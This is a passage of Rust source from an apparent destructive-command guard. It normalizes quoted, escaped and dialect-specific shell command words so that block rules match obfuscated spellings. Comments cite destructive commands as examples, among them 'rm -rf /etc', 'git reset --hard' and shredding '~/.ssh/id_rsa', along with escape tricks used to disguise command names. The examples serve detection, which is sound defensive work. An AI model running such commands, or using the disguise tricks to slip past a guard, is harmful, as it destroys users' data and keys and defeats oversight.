        // Only strip leading backslashes when it looks like an escaped command word.
        // This avoids turning escaped quotes (e.g., `\"`) into real quotes, which can
        // change tokenization on subsequent normalization passes.
        let first = stripped.as_bytes()[0];
        let looks_like_command =
            first.is_ascii_alphanumeric() || matches!(first, b'/' | b'.' | b'_' | b'~');
        if looks_like_command {
            out = stripped.to_string();
            changed = true;
        }
    }

    // Windows drive-letter paths (e.g. `C:\Windows\System32\diskpart.exe`) use the
    // backslash as a PATH SEPARATOR, not a bash escape. Stripping it would mangle
    // the path (`C:\Windows` -> `CWindows`) and defeat path normalization, so skip
    // the internal-backslash-escape removal for such tokens. The `X:\`/`X:/`
    // drive-letter form is unambiguous and does not occur in legitimate Unix
    // shell command words.
    let is_windows_drive_path = {
        let b = out.as_bytes();
        let start = usize::from(matches!(b.first(), Some(b'"' | b'\'')));
        b.len() >= start + 3
            && b[start].is_ascii_alphabetic()
            && b[start + 1] == b':'
            && matches!(b[start + 2], b'\\' | b'/')
    };

    // Strip internal backslash escapes before regular ASCII letters.
    // In bash, `g\it` is equivalent to `git` because backslash makes the next char literal.
    // We only strip backslashes before alphanumeric chars to avoid breaking special escapes.
    if !windows_shell && !is_windows_drive_path && out.contains('\\') {
        let mut result = String::with_capacity(out.len());
        let mut chars = out.chars().peekable();
        let mut local_changed = false;
        while let Some(c) = chars.next() {
            if c == '\\' {
                if let Some(&next) = chars.peek() {
                    // Only strip backslash before regular letters/digits (not special chars)
                    if next.is_ascii_alphanumeric() {
                        // Skip the backslash, keep the letter
                        local_changed = true;
                        continue;
                    }
                }
            }
            result.push(c);
        }
        if local_changed {
            out = result;
            changed = true;
        }
    }

    // Handle mixed quoting concatenation: g'i't -> git, "g"it -> git, etc.
    // In bash, adjacent quoted and unquoted sections concatenate into a single word.
    let has_shell_quotes = if dialect == ShellDialect::Cmd {
        out.contains('"')
    } else {
        out.contains('\'') || out.contains('"')
    };
    if has_shell_quotes && out.len() > 2 {
        let mut result = String::with_capacity(out.len());
        let mut chars = out.chars();
        let mut local_changed = false;
        while let Some(c) = chars.next() {
            if c == '"' || c == '\'' && dialect != ShellDialect::Cmd {
                let quote = c;
                // Look for matching close quote
                let mut found_close = false;
                let mut inner_str = String::new();
                while let Some(inner) = chars.next() {
                    if inner == quote {
                        found_close = true;
                        local_changed = true;
                        break;
                    }
                    inner_str.push(inner);
                }
                if !found_close {
                    // Unclosed quote - put quote back and keep the rest as is
                    result.push(quote);
                }
                result.push_str(&inner_str);
            } else {
                result.push(c);
            }
        }
        if local_changed {
            out = if windows_shell || !starts_command {
                result
            } else {
                keep_quoted_path_word_whole(result)
            };
            changed = true;
        }
    }

    // Shell redirections may be attached directly to the command word
    // (`"git">/dev/null`, `git.exe>/tmp/log`). Insert a space before the
    // first redirection operator so downstream matching sees the command word
    // and the redirection as separate shell tokens. Numeric file-descriptor
    // redirects like `2>/dev/null` are left alone.
    if let Some(redirection_idx) = attached_redirection_index(&out) {
        let head = &out[..redirection_idx];
        let tail = &out[redirection_idx..];
        let is_fd_redirect = head.chars().all(|c| c.is_ascii_digit());

        if !is_fd_redirect {
            let mut normalized_head = head.to_string();
            if normalized_head.to_ascii_lowercase().ends_with(".exe") && normalized_head.len() > 4 {
                normalized_head.truncate(normalized_head.len() - 4);
            }

            let candidate = format!("{normalized_head} {tail}");
            if candidate != out {
                out = candidate;
                changed = true;
            }
        }
    }

    // Strip Windows .exe extension from command words (e.g., git.exe -> git)
    if out.to_ascii_lowercase().ends_with(".exe") && out.len() > 4 {
        out.truncate(out.len() - 4);
        changed = true;
    }

    // Also strip .exe from inside quotes (e.g., "C:/path/git.exe" -> "C:/path/git")
    // This handles Windows paths with spaces that need to stay quoted
    let quote_check = match (out.as_bytes().first(), out.as_bytes().last()) {
        (Some(b'"'), Some(b'"')) if out.len() > 6 => {
            Some((b'"', out[1..out.len() - 1].to_string()))
        }
        (Some(b'\''), Some(b'\'')) if out.len() > 6 => {
            Some((b'\'', out[1..out.len() - 1].to_string()))
        }
        _ => None,
    };
    if let Some((q, inner)) = quote_check {
        if inner.to_ascii_lowercase().ends_with(".exe") {
            let inner_stripped = &inner[..inner.len() - 4];
            out = format!("{}{inner_stripped}{}", q as char, q as char);
            changed = true;
        }
    }

    // Check for matching quotes (both must be same type)
    let quote = match (out.as_bytes().first(), out.as_bytes().last()) {
        (Some(b'\''), Some(b'\'')) if dialect != ShellDialect::Cmd => Some(b'\''),
        (Some(b'"'), Some(b'"')) => Some(b'"'),
        _ => None,
    };

    if let Some(q) = quote {
        if out.len() >= 2 {
            let inner = &out[1..out.len() - 1];
            // Only unquote when it's clearly a single-token command word (no whitespace/separators).
            let inner_bytes = inner.as_bytes();
            let is_safe = !inner_bytes.is_empty()
                && !inner_bytes.iter().any(u8::is_ascii_whitespace)
                && !inner_bytes
                    .iter()
                    .any(|b| matches!(b, b'|' | b';' | b'&' | b'(' | b')'))
                && inner_bytes.first().is_some_and(|b| *b != q);

            if is_safe {
                out = inner.to_string();
                changed = true;
            }
        }
    }

    if windows_shell {
        let unquoted = out.trim_matches('"');
        if unquoted.contains(['\\', '/'])
            && let Some(base) = unquoted.rsplit(['\\', '/']).find(|part| !part.is_empty())
            && base != out
        {
            out = base.to_string();
            changed = true;
        }
    }

    if changed { Some(out) } else { None }
}

#[must_use]
#[allow(clippy::too_many_lines)]
pub fn normalize_command_word_token(token: &str) -> Option<String> {
    normalize_command_word_token_in_dialect(token, ShellDialect::Unknown, true)
}

fn attached_redirection_index(token: &str) -> Option<usize> {
    let bytes = token.as_bytes();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    for (idx, byte) in bytes.iter().copied().enumerate() {
        if escaped {
            escaped = false;
            continue;
        }

        if byte == b'\\' && !in_single {
            escaped = true;
            continue;
        }

        match byte {
            b'\'' if !in_double => {
                in_single = !in_single;
            }
            b'"' if !in_single => {
                in_double = !in_double;
            }
            b'&' if !in_single
                && !in_double
                && idx + 1 < bytes.len()
                && bytes[idx + 1] == b'>'
                && idx > 0
                && redirection_prefix_looks_like_command(&bytes[..idx])
                && !bytes[idx - 1].is_ascii_whitespace() =>
            {
                return Some(idx);
            }
            b'>' | b'<'
                if !in_single
                    && !in_double
                    && idx > 0
                    && redirection_prefix_looks_like_command(&bytes[..idx])
                    && !bytes[idx - 1].is_ascii_whitespace() =>
            {
                return Some(idx);
            }
            _ => {}
        }
    }

    None
}

fn redirection_prefix_looks_like_command(prefix: &[u8]) -> bool {
    prefix
        .iter()
        .any(|b| !matches!(b, b'&' | b'<' | b'>' | b'0'..=b'9'))
}

#[inline]
fn looks_like_subcommand_word(token: &str) -> bool {
    // Treat only simple alnum/underscore/dash words as subcommands.
    //
    // This intentionally excludes common path-like/expansion-like tokens (/, ., ~, $),
    // because stripping their quotes can change semantics for downstream parsers (e.g. rm).
    if token.is_empty() {
        return false;
    }

    let first = token.as_bytes()[0];
    if matches!(first, b'/' | b'.' | b'~' | b'$') {
        return false;
    }

    token
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'))
}

/// With `posix_quoting`, quotes and backslash escapes inside the word are
/// also removed, as the POSIX shell the caller proved does.
#[must_use]
fn normalize_subcommand_token(token: &str, posix_quoting: bool) -> Option<String> {
    let mut out = token.to_string();
    // Strip line continuations (backslash + newline) anywhere in the token
    let mut changed = if out.contains("\\\n") || out.contains("\\\r\n") {
        out = out.replace("\\\n", "").replace("\\\r\n", "");
        true
    } else {
        false
    };

    // Check for matching quotes (both must be same type)
    let quote = match (out.as_bytes().first(), out.as_bytes().last()) {
        (Some(b'\''), Some(b'\'')) => Some(b'\''),
        (Some(b'"'), Some(b'"')) => Some(b'"'),
        _ => None,
    };

    if let Some(q) = quote {
        if out.len() >= 2 {
            let inner = &out[1..out.len() - 1];
            // Only unquote when it's clearly a single-token command-ish word (no whitespace/separators).
            let inner_bytes = inner.as_bytes();
            let is_safe = !inner_bytes.is_empty()
                && !inner_bytes.iter().any(u8::is_ascii_whitespace)
                && !inner_bytes
                    .iter()
                    .any(|b| matches!(b, b'|' | b';' | b'&' | b'(' | b')'))
                && inner_bytes.first().is_some_and(|b| *b != q)
                && looks_like_subcommand_word(inner);

            if is_safe {
                out = inner.to_string();
                changed = true;
            }
        }
    }

    // Quotes and escapes inside a word are removed by a POSIX shell exactly
    // like quotes around it: `z''ap`, `z\ap` and `"z"ap` all pass `zap`. Read
    // them the same way when the result is the same kind of plain word, or a
    // rule (or a pack keyword) naming a subcommand, or a program a launcher
    // runs, never sees it (#592). The shared literal-word decoder refuses any
    // expansion or pattern, so those keep their quoting. Only for a proven
    // POSIX shell: elsewhere `Files\git` may be a Windows path, and joining
    // it would hide the `git` it names. That includes the generic pass that
    // re-reads text a POSIX pass already normalized.
    if posix_quoting
        && out.contains(['\'', '"', '\\'])
        && let Some(decoded) = decode_posix_literal_word(&out)
        && looks_like_subcommand_word(&decoded)
    {
        out = decoded.into_owned();
        changed = true;
    }

    if changed { Some(out) } else { None }
}

/// Quote state at a source boundary in a literal dcg syntax token.
///
/// PowerShell control/Unicode escapes are not ordinary escaped letters. The
/// shared syntax decoder intentionally retains its established matching view;
/// this narrower CLI proof must not turn `--ro`bot` into `--robot`, for example.
/// Returning `None` leaves those bytes opaque instead of inventing an option.
fn dcg_syntax_quote_state(token: &str, dialect: ShellDialect) -> Option<(PosixQuote, bool)> {
    let mut quote = PosixQuote::Unquoted;
    let mut ansi_c_quote = false;
    let mut chars = token.chars().peekable();
    while let Some(ch) = chars.next() {
        if quote == PosixQuote::Single && !ansi_c_quote {
            if ch == '\'' {
                if dialect == ShellDialect::PowerShell && chars.peek() == Some(&'\'') {
                    chars.next();
                } else {
                    quote = PosixQuote::Unquoted;
                }
            }
            continue;
        }
        if dialect == ShellDialect::PowerShell && ch == '`' {
            let escaped = chars.next()?;
            if matches!(
                escaped,
                '0' | 'a' | 'b' | 'e' | 'f' | 'n' | 'r' | 't' | 'u' | 'v'
            ) {
                return None;
            }
            continue;
        }
        if dialect == ShellDialect::Posix && ch == '\\' {
            chars.next()?;
            continue;
        }
        match (quote, ch) {
            (PosixQuote::Unquoted, '$')
                if dialect == ShellDialect::Posix && chars.peek() == Some(&'\'') =>
            {
                chars.next();
                quote = PosixQuote::Single;
                ansi_c_quote = true;
            }
            (PosixQuote::Unquoted, '\'') => quote = PosixQuote::Single,
            (PosixQuote::Unquoted, '"') => quote = PosixQuote::Double,
            (PosixQuote::Double, '"') => quote = PosixQuote::Unquoted,
            (PosixQuote::Single, '\'') => {
                quote = PosixQuote::Unquoted;
                ansi_c_quote = false;
            }
            _ => {}
        }
    }
    Some((quote, ansi_c_quote))
}

/// Canonicalize an inline --agent option without rewriting its opaque value.
fn normalize_dcg_agent_assignment(raw: &str, dialect: ShellDialect) -> Option<String> {
    let value_start = raw.find('=')? + 1;
    let prefix = &raw[..value_start];
    let (quote, ansi_c_quote) = dcg_syntax_quote_state(prefix, dialect)?;
    let (closing_quote, value_quote) = match quote {
        PosixQuote::Unquoted => ("", ""),
        PosixQuote::Single if ansi_c_quote => ("'", "$'"),
        PosixQuote::Single => ("'", "'"),
        PosixQuote::Double => ("\"", "\""),
    };
    // A quote spanning the option/value boundary can be closed just for the
    // syntax proof, then reopened in front of the unchanged value. Thus
    // "--a`gent=two words" becomes --agent="two words", not two argv words.
    let syntax = format!("{prefix}{closing_quote}");
    let mut decoder = ShellTokenDecoder::new(dialect);
    if decoder.decode(&syntax, ShellTokenRole::Syntax).as_deref() != Some("--agent=") {
        return None;
    }
    Some(format!("--agent={value_quote}{}", &raw[value_start..]))
}

pub(crate) fn dcg_global_option_has_no_value(word: &str) -> bool {
    matches!(
        word,
        "--robot"
            | "--verbose"
            | "--quiet"
            | "--legacy-output"
            | "--no-color"
            | "--no-suggestions"
            | "-q"
    ) || word
        .strip_prefix('-')
        .is_some_and(|flags| !flags.is_empty() && flags.bytes().all(|b| b == b'v'))
}

pub(crate) fn is_dcg_literal_agent_assignment(raw: &str, dialect: ShellDialect) -> bool {
    dcg_literal_word_is_static(raw, dialect)
        && normalize_dcg_agent_assignment(raw, dialect).is_some()
}

/// Recover one static CLI argv word without evaluating its source. The
/// PowerShell proof is intentionally narrower than the generic syntax view:
/// expressions, splats, control escapes and incomplete quoting remain opaque.
pub(crate) fn decode_dcg_literal_word(raw: &str, dialect: ShellDialect) -> Option<Cow<'_, str>> {
    match dialect {
        ShellDialect::Posix => decode_posix_literal_word(raw),
        ShellDialect::PowerShell => {
            if !dcg_literal_word_is_static(raw, dialect)
                || dcg_syntax_quote_state(raw, dialect)?.0 != PosixQuote::Unquoted
            {
                return None;
            }
            ShellTokenDecoder::new(dialect).decode(raw, ShellTokenRole::Syntax)
        }
        ShellDialect::Cmd if dcg_literal_word_is_static(raw, dialect) => {
            ShellTokenDecoder::new(dialect).decode(raw, ShellTokenRole::Syntax)
        }
        ShellDialect::Cmd | ShellDialect::Unknown => None,
    }
}

/// Whether a caller-tokenized CLI word has a fixed single-argument value.
/// No value is evaluated or rewritten. Quoted/escaped punctuation remains
/// data, while runtime expansion, splatting and expression syntax do not
/// establish argv ownership for a destructive-action proof.
pub(crate) fn dcg_literal_word_is_static(raw: &str, dialect: ShellDialect) -> bool {
    if dialect == ShellDialect::Posix {
        return decode_posix_literal_word(raw).is_some();
    }
    if dialect == ShellDialect::Cmd {
        // Environment/delayed expansion and the native Windows argv parser's
        // backslash-before-quote rules require a separate proof.
        if raw.contains(['%', '!']) || raw.contains("\\\"") {
            return false;
        }
        let mut quoted = false;
        let mut chars = raw.chars();
        while let Some(ch) = chars.next() {
            if ch == '"' {
                quoted = !quoted;
            } else if ch == '^' && !quoted {
                let Some(escaped) = chars.next() else {
                    return false;
                };
                // Cmd removes this caret, but the native executable parses
                // the resulting command line again. An unquoted space/tab
                // still splits argv, and a quote can absorb later words.
                if matches!(escaped, ' ' | '\t' | '"') {
                    return false;
                }
            }
        }
        return !quoted;
    }
    if dialect != ShellDialect::PowerShell {
        return false;
    }
    let mut quote = PosixQuote::Unquoted;
    let mut chars = raw.chars().peekable();
    while let Some(ch) = chars.next() {
        if quote == PosixQuote::Single {
            if ch == '\'' {
                if chars.peek() == Some(&'\'') {
                    chars.next();
                } else {
                    quote = PosixQuote::Unquoted;
                }
            }
            continue;
        }
        if ch == '`' {
            if chars.next().is_none() {
                return false;
            }
            continue;
        }
        match (quote, ch) {
            (PosixQuote::Unquoted, '\'') => quote = PosixQuote::Single,
            (PosixQuote::Unquoted, '"') => quote = PosixQuote::Double,
            (PosixQuote::Double, '"') => quote = PosixQuote::Unquoted,
            (_, '$') | (PosixQuote::Unquoted, '@' | '(' | ')' | '{' | '}' | '[' | ']' | ',') => {
                return false;
            }
            _ => {}
        }
    }
    quote == PosixQuote::Unquoted
}

/// Decode only dcg's CLI syntax following an already identified executable.
///
/// The general dequoting pass deliberately keeps the generic token stream for
/// PowerShell, so subexpressions and here-string data are not promoted into
/// command words. That stream cannot delimit PowerShell options containing a
/// backtick: it treats the escape as POSIX command substitution and may absorb
/// the rest of the command. Use the proven dialect for this bounded argv
/// prefix instead, without changing how the executable itself was identified.
/// Return the last consumed source offset so the general pass does not also
/// rewrite these option values or create overlapping replacements.
fn normalize_dcg_syntax_prefix(
    command: &str,
    start: usize,
    dialect: ShellDialect,
    replacements: &mut Vec<(Range<usize>, String)>,
) -> usize {
    let mut decoder = ShellTokenDecoder::new(dialect);
    let mut after_allowlist = false;
    let mut agent_value = false;
    let mut end = start;

    for token in tokenize_for_shell_dialect(&command[start..], dialect) {
        if token.kind == NormalizeTokenKind::Separator {
            break;
        }
        let range = start + token.byte_range.start..start + token.byte_range.end;
        let Some(raw) = command.get(range.clone()) else {
            break;
        };
        end = range.end;
        let Some(decoded) = decoder.decode(raw, ShellTokenRole::Syntax) else {
            // Do not normalize native argv after PowerShell's stop-parsing
            // token, including when the token itself was quoted or escaped.
            break;
        };
        let word = decoded.as_ref();
        let literal_syntax = dcg_syntax_quote_state(raw, dialect).is_some();
        let (may_replace, is_subcommand) = if std::mem::take(&mut agent_value) {
            // --agent consumes one argv word, even if it resembles an option
            // or a subcommand. Keep spaces, paths and runtime syntax opaque.
            (literal_syntax && looks_like_subcommand_word(word), false)
        } else if word == "--agent" {
            agent_value = true;
            (true, false)
        } else if let Some(replacement) = normalize_dcg_agent_assignment(raw, dialect) {
            if literal_syntax
                && word
                    .strip_prefix("--agent=")
                    .is_some_and(|value| value.is_empty() || looks_like_subcommand_word(value))
            {
                (true, false)
            } else {
                if replacement != raw {
                    replacements.push((range, replacement));
                }
                continue;
            }
        } else if let Some(value) = word.strip_prefix("--agent=") {
            // An ANSI-C encoded equals sign may have no literal source '='.
            // Keep the established whole-token proof for plain literal values.
            (
                literal_syntax && (value.is_empty() || looks_like_subcommand_word(value)),
                false,
            )
        } else if dcg_global_option_has_no_value(word) {
            (true, false)
        } else if word == "allowlist" && !after_allowlist {
            after_allowlist = true;
            (true, false)
        } else {
            // The first non-option is the actual subcommand, not data. Decode
            // its literal spelling too (`un`install`, `allowl`ist a`dd`), then
            // stop before any arguments that subcommand owns. Unknown options
            // and shell syntax terminate the prefix without being rewritten.
            (
                !word.starts_with('-') && looks_like_subcommand_word(word),
                true,
            )
        };
        if may_replace && literal_syntax && word != raw {
            replacements.push((range, decoded.into_owned()));
        }
        if is_subcommand {
            break;
        }
    }
    end
}

/// Normalize wrapper/segment command words for matching.
///
/// This removes harmless quoting around *executed* command tokens:
/// - `"git" reset --hard` → `git reset --hard`
/// - `sudo "/bin/rm" -rf /etc` → `sudo /bin/rm -rf /etc`
/// - `git.exe reset --hard` → `git reset --hard`
///
/// Quoted **arguments** are intentionally left alone *unless* they look like
/// subcommand words (e.g., `git "reset" --hard`). Path-like tokens (e.g. quoted
/// `/tmp/...` or `$TMPDIR/...`) keep their quoting, because stripping it can
/// change semantics for downstream parsers (notably `rm`).
#[must_use]
fn dequote_segment_command_words_in_dialect(command: &str, dialect: ShellDialect) -> Cow<'_, str> {
    // Fast path: most commands contain no quotes, backslashes, redirections, or
    // .exe extensions that need normalization. Check for these special cases to
    // enable token-aware normalization without paying the tokenizer cost for
    // ordinary commands.
    let needs_normalization = command
        .as_bytes()
        .iter()
        .any(|b| matches!(b, b'\'' | b'"' | b'\\' | b'<' | b'>'))
        || (dialect == ShellDialect::PowerShell && command.contains('`'))
        || command.to_ascii_lowercase().contains(".exe");

    if !needs_normalization {
        return Cow::Borrowed(command);
    }

    // Keep the established generic token stream for PowerShell here. Its
    // `$()` / here-string preservation is relied on by the evaluator's
    // conservative control-plane pass; the PowerShell-specific tokenizer can
    // otherwise reinterpret quoted subexpression data as command words. Cmd
    // needs its native token boundaries, while command-word replacement below
    // still receives the proven PowerShell dialect for Windows path handling.
    let token_dialect = if dialect == ShellDialect::PowerShell {
        ShellDialect::Unknown
    } else {
        dialect
    };
    let tokens = tokenize_for_shell_dialect(command, token_dialect);
    if tokens.is_empty() {
        return Cow::Borrowed(command);
    }

    let mut replacements: Vec<(Range<usize>, String)> = Vec::new();
    let mut segment_has_cmd = false;
    let mut current_cmd_word: Option<String> = None;
    let mut wrapper: NormalizeWrapper = NormalizeWrapper::None;
    let mut dcg_syntax_end = None;
    let mut dcg_native_tokens = None;

    for tok in &tokens {
        // The generic tokenizer may mistake a backtick in a PowerShell
        // option for command substitution and expose separators inside the
        // option's quoted value. The native prefix already owns those bytes,
        // including any such apparent separators; skip them before resetting
        // the command state.
        if dcg_syntax_end.is_some_and(|end| tok.byte_range.start < end) {
            continue;
        }
        if tok.kind == NormalizeTokenKind::Separator {
            segment_has_cmd = false;
            current_cmd_word = None;
            wrapper = NormalizeWrapper::None;
            dcg_syntax_end = None;
            continue;
        }

        let Some(token_text) = tok.text(command) else {
            // If we can't safely slice, fail open.
            return Cow::Borrowed(command);
        };

        if segment_has_cmd {
            // Check if we should skip dequoting for this command
            if let Some(cmd) = &current_cmd_word {
                if crate::context::SAFE_STRING_REGISTRY.is_all_args_data(cmd) {
                    continue;
                }
            }

            // Normalize subcommand-like words (e.g. git "reset" -> git reset), but do NOT strip
            // quoting from path-like tokens (e.g. rm "/tmp/foo", rm "$TMPDIR/foo").
            let cmd_single_quoted_data = dialect == ShellDialect::Cmd
                && token_text.starts_with('\'')
                && token_text.ends_with('\'');
            if !cmd_single_quoted_data
                && let Some(replacement) =
                    normalize_subcommand_token(token_text, dialect == ShellDialect::Posix)
            {
                replacements.push((tok.byte_range.clone(), replacement));
            }
            continue;
        }

        let current = token_text;

        // `command -v/-V ...` is a query, not execution.
        if matches!(wrapper, NormalizeWrapper::CommandQuery) {
            segment_has_cmd = true;
            wrapper = NormalizeWrapper::None;
            continue;
        }

        // Wrapper option (or wrapper option argument) - consume and continue.
        if wrapper.should_skip_token(current) {
            wrapper = wrapper.advance(current);
            continue;
        }

        // If a wrapper is active and this token isn't an option/assignment, the wrapper is done.
        if !matches!(wrapper, NormalizeWrapper::None) {
            wrapper = NormalizeWrapper::None;
        }

        // If we haven't found the command word yet, check wrappers/assignments.
        let posix_command_roles = matches!(dialect, ShellDialect::Posix | ShellDialect::Unknown);
        if posix_command_roles
            && let Some(next_wrapper) = NormalizeWrapper::from_command_word(current)
        {
            wrapper = next_wrapper;
            continue;
        }

        if posix_command_roles && is_env_assignment(current) {
            continue;
        }

        // Found the segment's command word.
        segment_has_cmd = true;

        // After `(` or a newline a quoted word is as likely an array element, a
        // call argument or a line of a script in another language, so it does
        // not get the one-program reading of a quoted path.
        let starts_command = !command[..tok.byte_range.start]
            .trim_end_matches([' ', '\t'])
            .ends_with(['(', '\n', '\r']);
        let replacement = normalize_command_word_token_in_dialect(current, dialect, starts_command);
        // Track the normalized command word for safe registry checks
        current_cmd_word = Some(replacement.clone().unwrap_or_else(|| current.to_string()));
        if matches!(dialect, ShellDialect::Posix | ShellDialect::PowerShell)
            && current_cmd_word.as_deref().is_some_and(|word| {
                let name = word.rsplit(['/', '\\']).next().unwrap_or(word);
                name.eq_ignore_ascii_case("dcg") || name.eq_ignore_ascii_case("dcg.exe")
            })
            && (dialect != ShellDialect::PowerShell || {
                // A generic token inside a quoted PowerShell subexpression
                // can look like an executable after its opening quote was
                // split off. Require an exact native source token before
                // interpreting the following bytes as dcg's CLI syntax.
                let native_tokens = dcg_native_tokens
                    .get_or_insert_with(|| tokenize_for_shell_dialect(command, dialect));
                native_tokens
                    .binary_search_by_key(&tok.byte_range.start, |native| native.byte_range.start)
                    .ok()
                    .and_then(|index| native_tokens.get(index))
                    .is_some_and(|native| {
                        native.kind == NormalizeTokenKind::Word
                            && native.byte_range == tok.byte_range
                    })
            })
        {
            dcg_syntax_end = Some(normalize_dcg_syntax_prefix(
                command,
                tok.byte_range.end,
                dialect,
                &mut replacements,
            ));
        }

        if let Some(repl) = replacement {
            replacements.push((tok.byte_range.clone(), repl));
        }
    }

    if replacements.is_empty() {
        return Cow::Borrowed(command);
    }

    // Apply replacements in-order.
    replacements.sort_by_key(|(r, _)| r.start);
    let mut out = String::with_capacity(command.len());
    let mut last = 0usize;
    for (range, replacement) in replacements {
        if range.start > last {
            out.push_str(&command[last..range.start]);
        }
        out.push_str(&replacement);
        last = range.end;
    }
    if last < command.len() {
        out.push_str(&command[last..]);
    }

    Cow::Owned(out)
}

#[must_use]
pub fn dequote_segment_command_words(command: &str) -> Cow<'_, str> {
    dequote_segment_command_words_in_dialect(command, ShellDialect::Unknown)
}

/// Decode caller-proven shell syntax into the pattern-matching view.
///
/// Bash ANSI-C quoting is decoded only at executable positions: the same bytes
/// in an argument can be inert data (`echo $'rm -rf /'`). Cmd carets have
/// different semantics: outside double quotes, Cmd removes them from ordinary
/// argv as well as the executable (`curl -^T`, `sc st^op`). The Cmd path
/// therefore decodes non-structural carets in every word while retaining
/// caret-escaped separators, redirections, whitespace, and quotes so literal
/// data cannot become an apparent command boundary. Escape decoding is linear
/// in the token length, and POSIX numeric escapes consume a fixed,
/// shell-defined maximum number of digits.
fn decode_segment_command_words_in_dialect(command: &str, dialect: ShellDialect) -> Cow<'_, str> {
    // `$'...'` is a strong, self-identifying POSIX/Bash syntax signal, so CLI
    // inspection commands without a proven dialect may decode it. A caret is
    // ordinary data outside Cmd, so it is decoded only when the hook envelope
    // proves Cmd syntax. PowerShell's backtick is handled the same way and,
    // like the Cmd caret, only once the envelope proves the dialect; its
    // semantic decoders cover the executable-reconstruction paths they parse,
    // but the regex packs still need the escape removed from the command name
    // (dcg#294).
    let decode_dialect = match dialect {
        ShellDialect::Posix | ShellDialect::Unknown if command.contains("$'") => {
            ShellDialect::Posix
        }
        ShellDialect::Cmd if command.contains('^') => return decode_cmd_pattern_view(command),
        // A backtick is ordinary data outside PowerShell (and POSIX command
        // substitution syntax), so this decode runs only when the caller
        // proved PowerShell syntax. Unlike the Cmd view it touches executable
        // positions only — see `decode_powershell_pattern_view`.
        ShellDialect::PowerShell if command.contains('`') => {
            return decode_powershell_pattern_view(command);
        }
        ShellDialect::Posix
        | ShellDialect::PowerShell
        | ShellDialect::Cmd
        | ShellDialect::Unknown => return Cow::Borrowed(command),
    };

    let tokens = tokenize_for_shell_dialect(command, decode_dialect);
    if tokens.is_empty() {
        return Cow::Borrowed(command);
    }

    let mut replacements: Vec<(Range<usize>, String)> = Vec::new();
    let mut segment_has_command = false;
    let mut wrapper = NormalizeWrapper::None;
    let mut decoder = ShellTokenDecoder::new(decode_dialect);

    for token in &tokens {
        if token.kind == NormalizeTokenKind::Separator {
            segment_has_command = false;
            wrapper = NormalizeWrapper::None;
            decoder = ShellTokenDecoder::new(decode_dialect);
            continue;
        }
        if segment_has_command {
            continue;
        }

        let Some(raw) = token.text(command) else {
            return Cow::Borrowed(command);
        };
        let Some(decoded) = decoder.decode(raw, ShellTokenRole::Syntax) else {
            continue;
        };
        let word = decoded.as_ref();

        if matches!(wrapper, NormalizeWrapper::CommandQuery) {
            segment_has_command = true;
            wrapper = NormalizeWrapper::None;
            continue;
        }
        if wrapper.should_skip_token(word) {
            wrapper = wrapper.advance(word);
            continue;
        }
        if !matches!(wrapper, NormalizeWrapper::None) {
            wrapper = NormalizeWrapper::None;
        }
        if let Some(next_wrapper) = NormalizeWrapper::from_command_word(word) {
            wrapper = next_wrapper;
            if word != raw {
                replacements.push((token.byte_range.clone(), word.to_string()));
            }
            continue;
        }
        if is_env_assignment(word) {
            continue;
        }

        segment_has_command = true;
        if word != raw {
            // A case-insensitive filesystem runs the same program for a name
            // in any case, and the escapes can spell it in another one
            // (`$'\x52\x4d'` is `RM`, which runs `rm`). Its base name is read
            // in lower case, as the packs spell it.
            let base = word.rfind('/').map_or(0, |slash| slash + 1);
            let mut decoded = word.to_string();
            decoded[base..].make_ascii_lowercase();
            replacements.push((token.byte_range.clone(), decoded));
        }
    }

    if replacements.is_empty() {
        return Cow::Borrowed(command);
    }

    let mut output = String::with_capacity(command.len());
    let mut last = 0usize;
    for (range, replacement) in replacements {
        if range.start > last {
            output.push_str(&command[last..range.start]);
        }
        output.push_str(&replacement);
        last = range.end;
    }
    if last < command.len() {
        output.push_str(&command[last..]);
    }
    Cow::Owned(output)
}

/// Try to normalize a command using path normalizers.
///
/// Tries `PATH_NORMALIZER` first (for unquoted paths), then `QUOTED_PATH_NORMALIZER`
/// (for quoted paths that may contain spaces).
fn apply_path_normalizers(base: &str) -> Option<String> {
    let bytes = base.as_bytes();
    let can_start_unquoted_path = bytes.first() == Some(&b'/')
        || matches!(
            bytes,
            [drive, b':', separator, ..]
                if drive.is_ascii_alphabetic() && matches!(separator, b'/' | b'\\')
        );
    if can_start_unquoted_path {
        if let Ok(Cow::Owned(replaced)) = PATH_NORMALIZER.try_replacen(base, 1, "$1") {
            return Some(replaced);
        }
        return None;
    }
    // The quoted normalizer is likewise anchored to `"`. Do not initialize
    // either comparatively expensive regex automaton for an ordinary bare
    // command that cannot possibly match.
    if bytes.first() == Some(&b'"')
        && let Ok(Cow::Owned(replaced)) = QUOTED_PATH_NORMALIZER.try_replacen(base, 1, "$1")
    {
        return Some(replaced);
    }
    None
}

fn normalize_decoded_command(command: &str, dialect: ShellDialect) -> Cow<'_, str> {
    let decoded = decode_segment_command_words_in_dialect(command, dialect);
    match decoded {
        Cow::Borrowed(base) => {
            let dequoted = dequote_segment_command_words_in_dialect(base, dialect);
            match &dequoted {
                Cow::Borrowed(value) => {
                    apply_path_normalizers(value).map_or_else(|| dequoted, Cow::Owned)
                }
                Cow::Owned(value) => {
                    apply_path_normalizers(value).map_or_else(|| dequoted, Cow::Owned)
                }
            }
        }
        Cow::Owned(decoded) => {
            let dequoted = dequote_segment_command_words_in_dialect(&decoded, dialect);
            let base = dequoted.into_owned();
            apply_path_normalizers(&base).map_or_else(|| Cow::Owned(base), Cow::Owned)
        }
    }
}

/// GNU tools that macOS (Homebrew coreutils) and the BSDs install with a `g`
/// prefix beside the system's own: `grm` is GNU rm.
///
/// Only rm is rewritten here. Its verdicts come from the rm parser, which
/// normalizes each segment through this function. `gshred`, `gunlink`,
/// `gtruncate`, `gmv` and `gfind` are judged by regex rules that the hook
/// matches on a view this rewrite does not reach, and a safe pattern must
/// also match the raw text: listing them here left `gshred -u ~/.ssh/id_rsa`
/// allowed in the hook and denied `gfind /tmp/x -delete`, which plain find
/// may do. The evaluator reads those through [`gnu_prefixed_program_view`].
pub(crate) const GNU_PREFIXED_TOOLS: &[&str] = &["rm"];

/// The GNU tools [`gnu_prefixed_program_view`] reads under their plain name:
/// the ones whose `g` spelling no rule judged. rm is here too, so a `grm`
/// that only this view brings to a rule (`gfind /tmp/x -exec grm -rf {} +`)
/// is read as well. The other `g` tools (`gcp`, `gdd`, `gtee`, `gchmod`, …)
/// already got their plain name's verdict.
